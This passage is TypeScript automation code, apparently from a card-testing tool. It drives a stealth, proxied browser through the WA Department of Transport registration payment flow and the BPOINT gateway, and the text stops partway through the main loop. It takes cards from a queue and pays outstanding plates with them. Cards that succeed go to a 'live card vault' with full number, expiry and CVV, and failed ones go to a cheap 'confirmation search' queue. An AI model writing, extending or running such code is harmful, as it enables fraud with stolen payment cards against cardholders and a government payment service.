import type { Browser, BrowserContext, Page } from 'playwright';
import * as fs from 'fs';
import * as path from 'path';
import { fileURLToPath, pathToFileURL } from 'url';
import { launchStealthBrowser, isProxyEnabled, setProxyEnabled } from './browser.js';
import { classifyCheckoutOutcome, CheckoutStatus } from './seams.js';
import {
  getSelectedTerm,
  logger,
  writeJsonFile,
  waitForPageReady,
  isPageUsable,
  StepTimer,
  clickFirst,
  getExpiryMonthYear,
  fillCardDetails,
  waitForCardSelection,
  screenshotsDir,
  dataDir,
  logFile,
  waHitsFile,
  waCheckoutResultsFile,
  pendingPaymentFile,
  selectedCardFile,
  cardQueueFile,
  termConfigFile,
  liveCardVaultFile,
  ppsrCardsFile,
  checkoutResultsDir,
  scannerResultsDir,
  isFastMode,
  pace,
  isRetestMode,
  clearRetestMode,
  waitForSearchOutcome,
  classifySearchPage,
  type SearchOutcome,
} from './checkout_helpers.js';
import { popNextPlate, markPlate, getQueue as plateGetQueue, clearQueue as plateClearQueue, setQueue } from './plate_store.js';
import { lookupBin, extractBin } from './bin_lookup.js';
import { getPageText } from './checkout_helpers.js';

export {
  getSelectedTerm,
  logger,
  waitForPageReady,
  isPageUsable,
  StepTimer,
  clickFirst,
  getExpiryMonthYear,
  fillCardDetails,
  waitForCardSelection,
};

export {};

const currentDir = path.dirname(fileURLToPath(import.meta.url));
const rootDir = path.resolve(currentDir, '..');

if (!fs.existsSync(screenshotsDir)) fs.mkdirSync(screenshotsDir, { recursive: true });

/** Route card to PPSR (dead) or live card vault (live) based on checkout outcome */
function routeCardAfterCheckout(
  plate: string,
  status: CheckoutStatus,
  cardInfo: any
) {
  if (!cardInfo || typeof cardInfo !== 'object' || !cardInfo.card_number) return;

  const num = String(cardInfo.card_number || '').replace(/\s/g, '');
  if (!num || num.length < 13) return;

  const { mm, yy } = getExpiryMonthYear(cardInfo);
  const cvv = cardInfo.cvv || cardInfo.csc || '';
  const holderName = cardInfo.cardholder_name || cardInfo.holderName || cardInfo.name || 'Unknown';

  if (status === 'SUCCESS') {
    // Live card — add to live card vault
    const vaultEntry = {
      card_number: num,
      card_last4: num.slice(-4),
      expiry_month: mm,
      expiry_year: yy,
      cvv,
      cardholder_name: holderName,
      source_plate: plate,
      verified_at: new Date().toISOString(),
    };

    let vault: any[] = [];
    if (fs.existsSync(liveCardVaultFile)) {
      try { vault = JSON.parse(fs.readFileSync(liveCardVaultFile, 'utf8')); } catch {}
    }

    // Avoid duplicates (same card number)
    if (vault.some(c => c.card_number === num)) {
      logger(`Card ****${num.slice(-4)} already in vault, skipping duplicate`, 'debug', { indent: 2 });
      return;
    }

    vault.push(vaultEntry);
    writeJsonFile(liveCardVaultFile, vault);
    logger(`Card ****${num.slice(-4)} routed to LIVE CARD VAULT (verified on plate ${plate})`, 'success', { indent: 2 });

  } else if (status === 'FAILED' || status === 'SUBMIT_NOT_CONFIRMED') {
    // Dead card — append to PPSR input_cards.txt for $2 confirmation search
    const ppsrLine = `${num}|${mm}|${yy}|${cvv}`;
    // Dedup: check if card already in PPSR queue before appending
    const existingPpsr = fs.existsSync(ppsrCardsFile) ? fs.readFileSync(ppsrCardsFile, 'utf-8').split('\n').filter(Boolean) : [];
    if (!existingPpsr.some(l => l.trim() === ppsrLine)) {
      fs.appendFileSync(ppsrCardsFile, ppsrLine + '\n');
      logger(`Card ****${num.slice(-4)} routed to PPSR (dead — status: ${status}, plate: ${plate})`, 'warning', { indent: 2 });
    } else {
      logger(`Card ****${num.slice(-4)} already in PPSR queue, skipping duplicate`, 'debug', { indent: 2 });
    }
  }
}

/** Statuses shown in Checkout Results UI: live (SUCCESS) and fail only. */
const RECORDABLE_CHECKOUT_STATUSES = new Set<CheckoutStatus>([
  'SUCCESS',
  'FAILED',
  'SUBMIT_NOT_CONFIRMED', // soft fail after payment attempt
  'UNKNOWN', // recorded so ambiguous post-submit states are not silently dropped
]);

/** Unique result screenshot filename (avoids overwriting prior runs for the same plate). */
function resultScreenshotName(plate: string, kind: 'result' | 'crash' = 'result'): string {
  return `checkout_${plate}_${Date.now()}_${kind}.png`;
}

/** Collect lowercased body text from main page + all child frames (BPOINT). */
async function collectCheckoutPageText(page: Page): Promise<string> {
  let text = (await page.innerText('body').catch(() => '')).toLowerCase();
  for (const fr of page.frames()) {
    if (fr === page.mainFrame()) continue;
    try {
      const ft = await fr.locator('body').innerText().catch(() => '');
      text += ' ' + (ft || '').toLowerCase();
    } catch {}
  }
  return text;
}

/** Save standardized checkout result entry (used for success, failure, etc.)
 *  Skips NO_PAYMENT_REQUIRED and other non-card outcomes so UI only shows live/fail. */
async function saveCheckoutResult(
  plate: string,
  status: CheckoutStatus,
  outcomeReason: string,
  searchUrl: string,
  paymentUrl: string,
  cardInfo: any, // string (last4 for compat) | full card object | null/'' 
  submitted: boolean,
  totalTime: string,
  screenshotFile: string | null = null
) {
  if (!RECORDABLE_CHECKOUT_STATUSES.has(status)) {
    logger(
      `Not recording ${status} for ${plate} in Checkout Results (skip/no-pay/non-card)`,
      'debug',
      { indent: 2 }
    );
    return;
  }

  let card_number: string | null = null;
  let card_last4: string | null = null;
  let card_expiry: string | null = null;
  let card_cvv: string | null = null;
  let cardholder_name: string | null = null;

  if (cardInfo) {
    if (typeof cardInfo === 'object' && cardInfo.card_number) {
      const num = String(cardInfo.card_number || '').replace(/\s/g, '');
      const digits = num.replace(/\D/g, '');
      card_last4 = digits.length >= 4 ? digits.slice(-4) : (num.length >= 4 ? num.slice(-4) : null);
      // Persist full PAN in checkout results (Database Checkout Logs).
      card_number = num || null;
      const { mm, yy } = getExpiryMonthYear(cardInfo);
      card_expiry = mm && yy ? `${mm}/${yy}` : null;
      card_cvv = cardInfo.cvv || cardInfo.csc || cardInfo.cvc || cardInfo.card_cvv || null;
      cardholder_name = cardInfo.cardholder_name || cardInfo.holderName || cardInfo.name || null;
    } else if (typeof cardInfo === 'string' && cardInfo) {
      // legacy last4 only — cannot reconstruct the full PAN
      card_number = `****${cardInfo}`;
      card_last4 = cardInfo;
    }
  }

  const now = new Date().toISOString();
  const binInfo = lookupBin(card_number);
  const bin = binInfo?.bin || extractBin(card_number);

  const resultData = {
    plate,
    timestamp: now,
    transaction_date: now,
    status,
    card_number,
    card_last4,
    bin,
    bin_info: binInfo,
    card_expiry,
    card_cvv,
    cardholder_name,
    screenshot: screenshotFile,
    search_url: searchUrl,
    payment_url: paymentUrl,
    submitted,
    outcome_reason: outcomeReason,
    total_time: totalTime,
  };
  let currentResults: any[] = [];
  if (fs.existsSync(waCheckoutResultsFile)) {
    try { currentResults = JSON.parse(fs.readFileSync(waCheckoutResultsFile, 'utf8')); } catch {}
  }
  currentResults.push(resultData);
  writeJsonFile(waCheckoutResultsFile, currentResults);
}

const isMain = import.meta.url === pathToFileURL(path.resolve(process.argv[1] || '')).href;

if (isMain) {
  (async () => {
  if (!fs.existsSync(waHitsFile)) {
    logger('Error: wa_hits.txt not found.', 'error');
    return;
  }

  // Session statistics
  const sessionStats = {
    total: 0,
    success: 0,
    failed: 0,
    crashes: 0,
    skipped: 0,
    startTime: Date.now(),
  };

  logger('═══════════════════════════════════════════════════════════', 'section', { timestamp: false });
  logger('WA INTERACTIVE CHECKOUT SESSION STARTED', 'section', { timestamp: false });
  logger('═══════════════════════════════════════════════════════════', 'section', { timestamp: false });

  // Check if proxy should be enabled
  const proxyConfigFile = path.join(dataDir, 'proxy_enabled.json');
  if (fs.existsSync(proxyConfigFile)) {
    try {
      const proxyCfg = JSON.parse(fs.readFileSync(proxyConfigFile, 'utf-8'));
      if (proxyCfg.enabled) {
        setProxyEnabled(true);
        logger(`[PROXY] Bright Data proxy enabled for checkout`, 'info', { indent: 1 });
      }
    } catch {}
  }

  // Read headless mode from config (set by dashboard UI)
  let headlessMode = true;
  const headlessConfigFile = path.join(dataDir, 'wa_headless.json');
  if (fs.existsSync(headlessConfigFile)) {
    try {
      const headlessCfg = JSON.parse(fs.readFileSync(headlessConfigFile, 'utf-8'));
      headlessMode = headlessCfg.headless !== false;
    } catch {}
  }
  logger(`Browser mode: ${headlessMode ? 'headless' : 'non-headless (visible)'}`, 'info', { indent: 1 });
  const fast = isFastMode();
  if (fast) {
    logger('FAST mode on (CHECKOUT_FAST) — shorter waits, fewer screenshots', 'info', { indent: 1 });
  }
  const retestMode = isRetestMode();
  if (retestMode) {
    logger('RETEST mode: skip no-payment plates and try next until a payable plate is found, then stop', 'info', { indent: 1 });
  }

  let browser: Browser;
  let context: BrowserContext;
  let page: Page;

  try {
    const launched = await launchStealthBrowser({ proxy: isProxyEnabled(), headless: headlessMode });
    browser = launched.browser;
    context = launched.context;
    page = await context.newPage();
  } catch (e: any) {
    logger(`Failed to launch browser: ${e.message || e}`, 'error');
    if (String(e.message || e).includes("Executable doesn't exist") || String(e.message || e).includes('playwright install')) {
      logger('Run `npx playwright install chromium` to install required browser binaries.', 'error');
    }
    return;
  }

  let isShuttingDown = false;
  // Circuit breaker: consecutive network-level failures (WAF block / connection
  // reset) before giving up on the session. Plates are pushed back to the queue
  // so a temporary block does not burn the whole list as FAILED.
  let consecutiveNetErrors = 0;
  let abortSession = false;
  const cleanShutdown = async () => {
    if (isShuttingDown) return;
    isShuttingDown = true;
    try { await browser?.close(); } catch {}
    process.exit(0);
  };
  process.on('SIGINT', cleanShutdown);
  process.on('SIGTERM', cleanShutdown);

  try {
    while (true) {
      // Stop if no cards are loaded in queue (manual intervention is disabled, don't run plates without cards)
      let availableCards: any[] = [];
    if (fs.existsSync(cardQueueFile)) {
      try { availableCards = JSON.parse(fs.readFileSync(cardQueueFile, 'utf-8')); } catch {}
    }
    if (!Array.isArray(availableCards) || availableCards.length === 0) {
      logger('No cards available in Cards Queue — stopping checkout session (manual intervention disabled)', 'warning');
      break;
    }

    // Prefer plate_store (syncs wa_hits.txt); fall back to raw file if store empty but file has lines
    let plate = popNextPlate();
    if (!plate) {
      const hits = fs.readFileSync(waHitsFile, 'utf8').trim().split('\n').filter(l => l.trim());
      if (hits.length === 0) break;
      // Re-sync file into store and pop again
      plate = hits[0].trim();
      const rest = hits.slice(1);
      fs.writeFileSync(waHitsFile, rest.join('\n') + (rest.length ? '\n' : ''));
    }
    const remainingAfter = plateGetQueue();

    sessionStats.total++;
    const checkoutTimer = new StepTimer(`checkout_${plate}`);

    logger(`───────────────────────────────────────────────────────────`, 'section', { timestamp: false });
    logger(
      `Processing Plate: ${plate} (${sessionStats.total}/${sessionStats.total + remainingAfter.length})${retestMode ? ' [retest]' : ''}`,
      'info'
    );
    if (retestMode && remainingAfter.length > 0) {
      logger(`Retest fallback queue: ${remainingAfter.length} plate(s) after this if no payment due`, 'debug', { indent: 1 });
    }
    logger(`───────────────────────────────────────────────────────────`, 'section', { timestamp: false });

    // Check if browser is still usable, relaunch if needed
    if (!(await isPageUsable(page))) {
      logger('Browser closed unexpectedly, relaunching...', 'warning', { indent: 1 });
      try {
        await browser.close();
      } catch {}
      const launched = await launchStealthBrowser({ proxy: isProxyEnabled(), headless: headlessMode });
      browser = launched.browser;
      context = launched.context;
      page = await context.newPage();
      logger('Browser relaunched successfully', 'success', { indent: 1 });
    }

    let url1 = 'unknown';
    let postClickUrl = 'unknown';
    let status: CheckoutStatus = 'UNKNOWN';
    let outcomeReason = '';
    let selectedCardLast4 = '';
    let selectedCard: any = null;
    let totalTime = '';
    let submitted = false;

    try {
      // Step 1: Search for plate
      logger('Step 1: Searching for plate...', 'info', { indent: 1 });
      const step1Timer = new StepTimer('search');

      const ACCOUNT_LOOKUP_URL = 'https://online.transport.wa.gov.au/webExternal/accountlookup/';
      const SEARCH_ATTEMPTS = 3;
      let searchOutcome: SearchOutcome = 'form';
      let searchClicked = false;

      for (let attempt = 1; attempt <= SEARCH_ATTEMPTS; attempt++) {
        if (attempt > 1) {
          // A silent search failure leaves the bare form in place with the plate still
          // typed in; a fresh navigation (new Wicket page version + new conversation)
          // is far more reliable than clicking Search again on the re-rendered form.
          logger(`Search attempt ${attempt}/${SEARCH_ATTEMPTS}: reloading account lookup...`, 'warning', { indent: 2 });
          await page.waitForTimeout(pace(1200, 0.3, 200));
        }

        await page.goto(ACCOUNT_LOOKUP_URL, {
          waitUntil: 'domcontentloaded',
          timeout: fast ? 20000 : 30000,
        });
        await page.waitForSelector('input[name="plateTextField"]', { timeout: fast ? 10000 : 15000 });
        await page.fill('input[name="plateTextField"]', plate);

        searchClicked = await clickFirst(page, [
          'input[type="submit"][value*="Search"]',
          'button:has-text("Search")',
          'a:has-text("Search")',
        ], 'Search');

        if (!searchClicked) {
          logger('Search button not found on account lookup page', 'warning', { indent: 2 });
          continue;
        }

        // Wait for a real result instead of a fixed sleep: the lookup renders the
        // results panel (server round-trip) a moment after the submit click.
        searchOutcome = await waitForSearchOutcome(page, plate, fast ? 12000 : 20000);
        if (searchOutcome !== 'form') break;
        logger(`Search attempt ${attempt}/${SEARCH_ATTEMPTS} did not take effect (still on bare form)`, 'warning', { indent: 2 });
      }

      if (!searchClicked) {
        throw new Error('Search button not found');
      }

      await waitForPageReady(page);

      // Debug: save page state
      url1 = page.url();
      logger(`Search completed (${step1Timer.end()}) - URL: ${url1}`, 'success', { indent: 2 });
      // Site is reachable again — reset the network circuit breaker.
      consecutiveNetErrors = 0;
      if (!fast) {
        await page.screenshot({ path: path.join(screenshotsDir, `step1_search_${plate}.png`) });
      }

      // Post-search state detection: handle stale "Payment Due" hits or already-paid plates
      // (truthpack + observed error: feedbackPanelERROR with "no payments currently required")
      let pageTextForCheck = '';
      try {
        pageTextForCheck = (await page.innerText('body').catch(() => '')).toLowerCase();
      } catch {}
      const plateLower = plate.toLowerCase();
      const hasNoPaymentError = searchOutcome === 'no_payment' &&
        (pageTextForCheck.includes(`no payments currently required for vehicle ${plateLower}`) ||
         pageTextForCheck.includes(`no payment required for vehicle ${plateLower}`) ||
         (await page.locator('.feedbackPanelERROR').innerText().catch(() => '').then(t =>
           t.toLowerCase().includes(`no payments currently required for vehicle ${plateLower}`) ||
           t.toLowerCase().includes(`no payment required for vehicle ${plateLower}`)
         ).catch(() => false)));

      if (hasNoPaymentError) {
        // Plate already popped from queue at loop start — mark no_pay, try next plate.
        logger(`Post-search: ${plate} has no outstanding payment. Removed from store → next plate.`, 'warning', { indent: 1 });
        markPlate(plate, 'no_payment', 'No payments currently required');
        status = 'NO_PAYMENT_REQUIRED';
        sessionStats.skipped = (sessionStats.skipped || 0) + 1;
        await page.waitForTimeout(pace(400, 0.1, 50));
        continue;
      }

      if (searchOutcome === 'form') {
        // Every attempt ended on the bare search form: the lookup never executed.
        // NOT "no payment due" (the "Press Search..." hint is default form text).
        logger(`Search did not take effect after ${SEARCH_ATTEMPTS} attempts — back on bare search form. Will retry plate later, NOT marking no-payment.`, 'error', { indent: 2 });
        await page.screenshot({ path: path.join(screenshotsDir, `step2_search_fail_${plate}.png`) });
        const html = await page.content();
        fs.writeFileSync(path.join(screenshotsDir, `step2_search_fail_${plate}.html`), html);
        throw new Error('Search submit failed silently (back on bare search form, no results rendered)');
      }

      // Step 2: Proceed to Confirmation
      logger('Step 2: Proceeding to confirmation...', 'info', { indent: 1 });
      const step2Timer = new StepTimer('confirmation');

      const proceeded = await clickFirst(page, [
        // Actual account-details page control (verified live): name=proceedToPaymentAjaxButton,
        // value "Proceed to Payment Options".
        'input[name="proceedToPaymentAjaxButton"]',
        'input[type="submit"][value*="Proceed to Payment Options"]',
        'input[value*="Proceed to Payment Options"]',
        'input[type="submit"][value*="Proceed to Confirmation"]',
        'input[value*="Proceed to Confirmation"]',
        'a:has-text("Proceed to Confirmation")',
        'button:has-text("Proceed to Confirmation")',
        'input[type="submit"][value*="Proceed"]',
        'input[value*="Proceed"]',
        'a:has-text("Proceed")',
        'button:has-text("Proceed")',
        'input[type="button"][value*="Proceed"]',
        '[role="button"]:has-text("Proceed")',
        'text=/Proceed.*Confirmation/i',
        'text=/Proceed/i',
      ], 'Proceed to Confirmation', 20000);

      if (!proceeded) {
        // Re-check current page state
        let postProceedText = '';
        try { postProceedText = (await page.innerText('body').catch(() => '')).toLowerCase(); } catch {}
        const stillNoPayment = postProceedText.includes('no payments currently required') ||
                               postProceedText.includes('no payment required for vehicle');

        // Search submit failed silently: page re-rendered as the bare search form
        // (default "Press Search..." hint present, no vehicle details, no feedbackPanelERROR).
        // This is NOT "no payment due" — the hint is just default text on the empty form.
        // Throw so the plate is retried on a later attempt instead of being removed.
        const backOnSearchForm =
          postProceedText.includes('press search to submit') &&
          classifySearchPage(postProceedText, plate) === 'form';
        if (backOnSearchForm) {
          logger('Search submit failed silently — back on bare search form (no results). Will retry, NOT marking no-payment.', 'error', { indent: 2 });
          await page.screenshot({ path: path.join(screenshotsDir, `step2_search_fail_${plate}.png`) });
          const html = await page.content();
          fs.writeFileSync(path.join(screenshotsDir, `step2_search_fail_${plate}.html`), html);
          throw new Error('Search submit failed silently (back on bare search form, no results rendered)');
        }

        if (stillNoPayment || hasNoPaymentError) {
          logger(`No "Proceed to Confirmation" (no payment due on ${plate}). Removed from store → next plate.`, 'warning', { indent: 1 });
          markPlate(plate, 'no_payment', 'No payments currently required');
          status = 'NO_PAYMENT_REQUIRED';
          sessionStats.skipped = (sessionStats.skipped || 0) + 1;
          await page.waitForTimeout(pace(400, 0.1, 50));
          continue;  // next plate in while loop
        }

        logger('Proceed button not found, saving debug information', 'error', { indent: 2 });
        await page.screenshot({ path: path.join(screenshotsDir, `step2_fail_${plate}.png`) });
        const html = await page.content();
        fs.writeFileSync(path.join(screenshotsDir, `step2_fail_${plate}.html`), html);
        throw new Error('Could not find Proceed button');
      }
      await waitForPageReady(page);

      // Additional verification that we are on a real confirmation/terms page (not still search)
      let confirmCheckText = '';
      try { confirmCheckText = (await page.innerText('body').catch(() => '')).toLowerCase(); } catch {}
      if (confirmCheckText.includes('press search to submit') && classifySearchPage(confirmCheckText, plate) === 'form') {
        // Clicked Proceed but landed back on the bare search form — silent search failure,
        // not "no payment due" (hint text is default text on the empty search form).
        logger('Landed back on bare search form after Proceed — silent search failure. Will retry.', 'error', { indent: 2 });
        await page.screenshot({ path: path.join(screenshotsDir, `step2_search_fail_${plate}.png`) });
        const html = await page.content();
        fs.writeFileSync(path.join(screenshotsDir, `step2_search_fail_${plate}.html`), html);
        throw new Error('Landed back on bare search form after Proceed (silent search failure)');
      }
      if (confirmCheckText.includes('no payments currently required')) {
        logger(`Landed on no-payment page for ${plate}. Removed from store → next plate.`, 'warning', { indent: 1 });
        markPlate(plate, 'no_payment', 'No payments currently required');
        status = 'NO_PAYMENT_REQUIRED';
        sessionStats.skipped = (sessionStats.skipped || 0) + 1;
        await page.waitForTimeout(pace(400, 0.1, 50));
        continue;
      }

      logger(`Confirmation page loaded (${step2Timer.end()})`, 'success', { indent: 2 });
      await page.screenshot({ path: path.join(screenshotsDir, `step2_confirm_${plate}.png`) });

      // Step 3: Confirmation checkbox + Continue
      logger('Step 3: Accepting terms and continuing...', 'info', { indent: 1 });
      const step3Timer = new StepTimer('terms');

      try {
        const checkbox = page.locator('input[type="checkbox"]').first();
        await checkbox.waitFor({ state: 'visible', timeout: 10000 });
        await checkbox.check();
        logger('Terms checkbox checked', 'debug', { indent: 2 });
      } catch {
        logger('No checkbox found, continuing...', 'debug', { indent: 2 });
      }

      const continueClicked = await clickFirst(page, [
        'input[type="submit"][value*="Continue"]',
        'input[value*="Continue"]',
        'button:has-text("Continue")',
        'a:has-text("Continue")',
        'input[type="submit"][name*="continue" i]',
        'button[name*="continue" i]',
        'text=/continue/i',
      ], 'Continue');

      if (!continueClicked) {
        // Check if we somehow ended up on a no-payment page
        let pageAtContinue = '';
        try { pageAtContinue = (await page.innerText('body').catch(() => '')).toLowerCase(); } catch {}
        // Only treat as no-payment when the explicit no-due message is present.
        // "press search" hint alone is default text on the empty search form and must NOT
        // be read as a no-payment signal (it also appears when a search silently failed).
        if (pageAtContinue.includes('no payments currently required')) {
          logger(`No Continue button (no payment due on ${plate}). Removed from store → next plate.`, 'warning', { indent: 1 });
          markPlate(plate, 'no_payment', 'No payments currently required');
          status = 'NO_PAYMENT_REQUIRED';
          sessionStats.skipped = (sessionStats.skipped || 0) + 1;
          await page.waitForTimeout(pace(400, 0.1, 50));
          continue;
        }
        // Bare search form after Continue = silent search failure — retry, do not remove plate.
        if (pageAtContinue.includes('press search to submit') && !pageAtContinue.includes(plateLower)) {
          logger('Back on bare search form after Continue — silent search failure. Will retry.', 'error', { indent: 2 });
          await page.screenshot({ path: path.join(screenshotsDir, `step3_search_fail_${plate}.png`) });
          const html = await page.content();
          fs.writeFileSync(path.join(screenshotsDir, `step3_search_fail_${plate}.html`), html);
          throw new Error('Back on bare search form after Continue (silent search failure)');
        }
        throw new Error('Continue button not found');
      }

      await waitForPageReady(page);
      logger(`Terms accepted (${step3Timer.end()})`, 'success', { indent: 2 });

      // Step 4: Select term (3/6/12 months based on user preference)
      logger('Step 4: Selecting registration term...', 'info', { indent: 1 });
      const step4Timer = new StepTimer('term_selection');
      const term = getSelectedTerm();
      logger(`Selected term: ${term} months`, 'debug', { indent: 2 });

      const termIndex = term === 3 ? 0 : term === 6 ? 1 : 2; // radio button index
      try {
        const radios = page.locator('input[type="radio"]');
        const radio = radios.nth(termIndex);
        await radio.waitFor({ state: 'visible', timeout: 10000 });
        await radio.check();
        logger(`Term selected: ${term} months`, 'success', { indent: 2 });
      } catch {
        try {
          await page.locator(`text=/${term} Months/i`).first().click();
          logger(`Term selected: ${term} months (text click)`, 'success', { indent: 2 });
        } catch {
          logger('Could not select term, may already be selected or page changed', 'warning', { indent: 2 });
        }
      }

      // Wait for Wicket AJAX from radio selection to complete before submitting
      await page.waitForTimeout(pace(3000));
      logger(`Term selection completed (${step4Timer.end()})`, 'success', { indent: 2 });

      // Click "Proceed to Payment" and wait for actual navigation to payment gateway.
      // This Wicket button does an AJAX form POST that redirects to an external payment page.
      logger('Step 5: Navigating to payment gateway...', 'info', { indent: 1 });
      const step5Timer = new StepTimer('payment_navigation');
      const preClickUrl = page.url();

      const proceedBtn = page.locator('#proceedToPaymentOrSubmitOrder, input[value*="Proceed to Payment"]').first();
      if (await proceedBtn.isVisible({ timeout: 5000 })) {
        // Use Promise.all to catch both click and navigation
        try {
          await Promise.all([
            page.waitForURL((url: URL) => url.toString() !== preClickUrl, { timeout: 30000 }),
            proceedBtn.click(),
          ]);
          logger('Payment gateway navigation triggered', 'debug', { indent: 2 });
        } catch {
          // Fallback: Wicket may do a same-page AJAX update (no URL change)
          logger('No URL change detected, waiting for page update...', 'debug', { indent: 2 });
          await page.waitForTimeout(pace(5000));
        }
      } else {
        // Fallback to generic clickFirst
        logger('Using fallback method to find payment button', 'debug', { indent: 2 });
        const paymentClicked = await clickFirst(page, [
          'input[type="submit"][value*="Proceed to Payment"]',
          'input[value*="Proceed to Payment"]',
          'a:has-text("Proceed to Payment")',
          'button:has-text("Proceed to Payment")',
          'input[value*="Proceed"]',
        ], 'Proceed to Payment');

        if (!paymentClicked) {
          throw new Error('Payment button not found');
        }

        // Wait for redirect
        try {
          await page.waitForURL((url: URL) => url.toString() !== preClickUrl, { timeout: 30000 });
        } catch {
          await page.waitForTimeout(pace(5000));
        }
      }

      // Extra settle time for payment gateway (often in an iframe)
      // WA DoT → BPOINT handoff can take 5-10s for the iframe to render
      await waitForPageReady(page, fast ? 10000 : 15000);
      await page.waitForTimeout(pace(5000, 0.5, 2000));

      // Wait specifically for a BPOINT iframe to appear (best-effort, don't fail if absent)
      try {
        await page.waitForFunction(
          () => {
            const frames = Array.from(document.querySelectorAll('iframe'));
            for (let i = 0; i < frames.length; i++) {
              const src = frames[i].src || frames[i].getAttribute('src') || '';
              if (src.includes('bpoint') || src.includes('webapi') || src.includes('cba.com.au')) return true;
            }
            return false;
          },
          { timeout: fast ? 8000 : 15000 }
        );
        // Give the iframe DOM time to populate after the src loads
        await page.waitForTimeout(pace(2000, 0.5, 800));
      } catch {
        // BPOINT iframe not detected via src — may be a same-origin or blob frame; proceed anyway
      }

      postClickUrl = page.url();
      logger(`Payment gateway loaded (${step5Timer.end()}) - URL: ${postClickUrl}`, 'success', { indent: 2 });
      await page.screenshot({ path: path.join(screenshotsDir, `step4_payment_${plate}.png`) });

      // Step 6: Wait for card selection from dashboard UI
      logger('Step 6: Waiting for card selection from dashboard...', 'info', { indent: 1 });
      const step6Timer = new StepTimer('card_selection');

      selectedCard = await waitForCardSelection(plate);
      selectedCardLast4 = selectedCard.card_number.slice(-4);
      logger(`Card selected: ****${selectedCard.card_number.slice(-4)} (${step6Timer.end()})`, 'success', { indent: 2 });

      // Step 7: Fill payment form (searches main page + iframes, waits up to 30s)
      logger('Step 7: Filling payment form...', 'info', { indent: 1 });
      const step7Timer = new StepTimer('form_fill');

      const fillResult = await fillCardDetails(page, selectedCard);
      if (!fillResult.formFound) {
        status = 'FORM_NOT_FOUND';
        outcomeReason = 'Payment form fields not found on page or iframe';
        logger(`Payment RESULT: ${status} (${step7Timer.end()})`, 'error', { indent: 2 });
        throw new Error(outcomeReason);
      }
      if (!fillResult.criticalFieldsFilled) {
        status = 'FAILED';
        outcomeReason = 'Card number or CVV field did not fill successfully';
        logger(`Payment RESULT: ${status} (${step7Timer.end()})`, 'error', { indent: 2 });
        throw new Error(outcomeReason);
      }
      logger(`Payment form filled (${step7Timer.end()})`, 'success', { indent: 2 });
      await page.screenshot({ path: path.join(screenshotsDir, `step5_filled_${plate}.png`) });

      // Step 8: Submit payment — button may be on main page or in BPOINT iframe
      logger('Step 8: Submitting payment...', 'info', { indent: 1 });
      const step8Timer = new StepTimer('payment_submit');

      // Try BPOINT iframe first (WA DoT always puts #submitbutton inside the BPOINT iframe)
      let usedFrame: any = null;
      const submitFrames = page.frames();
      for (const frame of submitFrames) {
        if (frame === page.mainFrame()) continue;
        try {
          const submitBtn = frame.locator('#submitbutton, button:has-text("Process Payment"), input[type="submit"], button[type="submit"], button:has-text("Pay"), input[value*="Pay"], input[value*="Submit"], button:has-text("Submit")').first();
          if (await submitBtn.isVisible({ timeout: fast ? 2000 : 3000 })) {
            try { await submitBtn.click(); }
            catch { await submitBtn.click({ force: true }); }
            submitted = true;
            usedFrame = frame;
            logger('Payment button clicked (iframe)', 'success', { indent: 2 });
            break;
          }
        } catch {}
      }

      // Fallback: try main page if iframe submit wasn't found
      if (!submitted) {
        submitted = await clickFirst(page, [
          '#submitbutton',
          'input[type="submit"][value*="Process"]',
          '#payButton',
          'button:has-text("Process Payment")',
          'button:has-text("Process payment")',
          'button:has-text("Pay")',
          'input[value*="Pay"]',
        ], 'Process Payment', fast ? 2000 : 5000);

        if (submitted) {
          logger('Payment button clicked (main page)', 'success', { indent: 2 });
        }
      }

      if (usedFrame) {
        // Give the BPoint AJAX/JS handler (ApiResponse) a moment to update the frame content
        await usedFrame.waitForTimeout(pace(1500)).catch(() => {});
      }

      if (!submitted) {
        logger('Payment button not found, attempting to continue anyway', 'warning', { indent: 2 });
      }

      // Wait for terminal payment result (decline banner or leave form / receipt).
      // Do NOT treat BPOINT field-validation "(success)" as a payment outcome.
      logger('Waiting for payment result...', 'info', { indent: 2 });
      await page.waitForTimeout(pace(3000, 0.2, 400));
      let resultText = '';
      let earlyTerminal = false;
      const resultPolls = fast ? 8 : 12;
      for (let i = 0; i < resultPolls; i++) {
        await page.waitForTimeout(pace(2000, 0.35, 300));
        try {
          resultText = await collectCheckoutPageText(page);
          const quick = classifyCheckoutOutcome(resultText, submitted, page.url());
          // Only stop early on definitive terminal outcomes (not UNKNOWN / still-on-form).
          if (quick.status === 'SUCCESS' || quick.status === 'FAILED') {
            logger(`Terminal result signal (${quick.status}) after poll ${i + 1}`, 'debug', { indent: 3 });
            earlyTerminal = true;
            break;
          }
        } catch {}
      }

      // Settle paint after AJAX/DOM update, then re-collect so screenshot matches classification.
      await page.waitForTimeout(pace(earlyTerminal ? 1500 : 500, 0.3, 200));
      try {
        await page.waitForLoadState('load', { timeout: pace(3000, 0.3, 500) });
      } catch {}
      resultText = await collectCheckoutPageText(page);

      const shotName = resultScreenshotName(plate, 'result');
      try {
        await page.screenshot({ path: path.join(screenshotsDir, shotName), fullPage: true });
      } catch (e) {
        logger(`Result screenshot failed: ${e}`, 'debug', { indent: 3 });
      }

      // Debug dump of final page + primary BPoint frame HTML for post-submit analysis
      try {
        const debugHtml = await page.content().catch(() => '<no content>');
        fs.writeFileSync(path.join(screenshotsDir, `payment_result_${plate}_${Date.now()}.html`), debugHtml);
        const frames = page.frames();
        for (const fr of frames) {
          if (fr.url().includes('bpoint')) {
            const frHtml = await fr.content().catch(() => '');
            if (frHtml) fs.writeFileSync(path.join(screenshotsDir, `payment_result_${plate}_bpoint_${Date.now()}.html`), frHtml);
            break;
          }
        }
      } catch (e) { logger(`Result HTML dump failed: ${e}`, 'debug', { indent: 3 }); }

      const result = resultText || (await collectCheckoutPageText(page));

      // Log snippet for diagnosis (especially UNKNOWN)
      const snippet = result.replace(/\s+/g, ' ').slice(0, 300);
      logger(`Result text snippet (debug): ${snippet}...`, 'debug', { indent: 2 });

      const outcome = classifyCheckoutOutcome(result, submitted, page.url());
      status = outcome.status;
      outcomeReason = outcome.reason;

      if (status === 'SUCCESS') {
        sessionStats.success++;
        logger(`Payment RESULT: SUCCESS (${step8Timer.end()})`, 'success', { indent: 2 });
      } else {
        sessionStats.failed++;
        logger(`Payment RESULT: ${status} (${step8Timer.end()})`, 'error', { indent: 2});
      }

      totalTime = checkoutTimer.end();
      logger(`Outcome reason: ${outcomeReason}`, 'debug', { indent: 2 });
      logger(`Result screenshot: ${shotName}`, 'debug', { indent: 2 });
      logger(`Total checkout time: ${totalTime}`, 'info', { indent: 1 });

